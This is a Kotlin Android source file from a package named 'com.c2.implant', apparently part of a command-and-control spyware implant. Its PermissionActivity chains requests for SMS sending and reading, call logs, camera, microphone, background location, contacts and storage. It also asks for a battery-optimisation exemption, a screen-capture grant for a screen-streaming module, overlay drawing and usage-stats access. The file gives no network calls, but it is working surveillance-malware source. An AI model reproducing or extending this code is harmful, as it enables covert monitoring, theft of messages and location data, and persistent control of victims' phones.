package com.c2.implant

import android.Manifest
import android.app.AppOpsManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.os.Process
import android.provider.Settings
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class PermissionActivity : AppCompatActivity() {

    private val projectionLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { result ->
        if (result.resultCode == RESULT_OK && result.data != null) {
            com.c2.implant.modules.ScreenStreamModule.setProjectionFromResult(
                this, result.resultCode, result.data!!
            )
        }
        onProjectionResolved()
    }

    private val overlayLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { onOverlayResolved() }

    private val usageLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { finishActivity() }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        requestRuntimePermissions()
    }

    private fun requestRuntimePermissions() {
        val candidates = mutableListOf(
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.WRITE_CALL_LOG,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.WRITE_CONTACTS,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
            Manifest.permission.POST_NOTIFICATIONS,
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            candidates += Manifest.permission.ACCESS_BACKGROUND_LOCATION
        }

        val needed = candidates.filter {
            isDeclared(it) &&
                ContextCompat.checkSelfPermission(this, it) !=
                    PackageManager.PERMISSION_GRANTED
        }

        if (needed.isNotEmpty()) {
            ActivityCompat.requestPermissions(
                this, needed.toTypedArray(), REQ_RUNTIME)
        } else {
            requestBatteryOptimizationExemption()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_RUNTIME) {
            requestBatteryOptimizationExemption()
        }
    }

    private fun requestBatteryOptimizationExemption() {
        try {
            val pm = getSystemService(POWER_SERVICE) as PowerManager
            if (pm.isIgnoringBatteryOptimizations(packageName)) {
                requestProjectionGrant()
                return
            }
            val intent = Intent(
                Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
            intent.data = Uri.parse("package:$packageName")
            startActivity(intent)
        } catch (_: Throwable) {}
        requestProjectionGrant()
    }

    private fun requestProjectionGrant() {
        try {
            val mpm = getSystemService(MEDIA_PROJECTION_SERVICE)
                as MediaProjectionManager
            projectionLauncher.launch(mpm.createScreenCaptureIntent())
        } catch (_: Throwable) {
            onProjectionResolved()
        }
    }

    private fun onProjectionResolved() {
        onPermissionsResolved()
    }

    private fun onPermissionsResolved() {
        if (!Settings.canDrawOverlays(this)) {
            Handler(Looper.getMainLooper()).post {
                try {
                    overlayLauncher.launch(
                        Intent(
                            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:$packageName")
                        )
                    )
                } catch (_: Throwable) {
                    onOverlayResolved()
                }
            }
            return
        }
        onOverlayResolved()
    }

    private fun onOverlayResolved() {
        if (!hasUsageStatsAccess()) {
            Handler(Looper.getMainLooper()).post {
                try {
                    usageLauncher.launch(
                        Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS)
                    )
                } catch (_: Throwable) {
                    finishActivity()
                }
            }
            return
        }
        finishActivity()
    }

    private fun finishActivity() {
        if (!isFinishing) {
            setResult(RESULT_OK)
            finish()
        }
    }

    private fun isDeclared(permission: String): Boolean = try {
        packageManager.getPermissionInfo(permission, 0)
        true
    } catch (_: PackageManager.NameNotFoundException) {
        false
    }

    private fun hasUsageStatsAccess(): Boolean {
        return try {
            val appOps = getSystemService(Context.APP_OPS_SERVICE)
                as AppOpsManager
            val mode = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                appOps.unsafeCheckOpNoThrow(
                    AppOpsManager.OPSTR_GET_USAGE_STATS,
                    Process.myUid(),
                    packageName
                )
            } else {
                @Suppress("DEPRECATION")
                appOps.checkOpNoThrow(
                    AppOpsManager.OPSTR_GET_USAGE_STATS,
                    Process.myUid(),
                    packageName
                )
            }
            mode == AppOpsManager.MODE_ALLOWED
        } catch (_: Exception) {
            false
        }
    }

    companion object {
        private const val REQ_RUNTIME = 4242
    }
}